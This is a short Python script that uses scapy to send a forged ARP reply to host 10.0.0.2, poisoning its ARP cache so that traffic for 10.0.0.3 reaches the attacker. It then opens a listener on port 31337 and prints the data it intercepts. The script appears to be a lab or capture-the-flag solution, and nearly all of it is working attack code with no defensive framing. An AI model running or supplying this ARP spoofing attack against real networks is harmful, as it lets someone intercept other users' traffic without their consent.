import socket

from scapy.layers.l2 import ARP
from scapy.sendrecv import send

# Prerequisite: ip addr add 10.0.0.3/24 dev eth0
# Poison arp cache
arp_packet = ARP(psrc="10.0.0.3", pdst="10.0.0.2", op=2)
send(arp_packet)

# Listen
sock = socket.socket()
sock.bind(("10.0.0.3", 31337))
sock.listen()
while True:
    try:
        conn, _ = sock.accept()
        packet = conn.recv(1024)
        print(packet)
        conn.close()
    except ConnectionError:
        continue
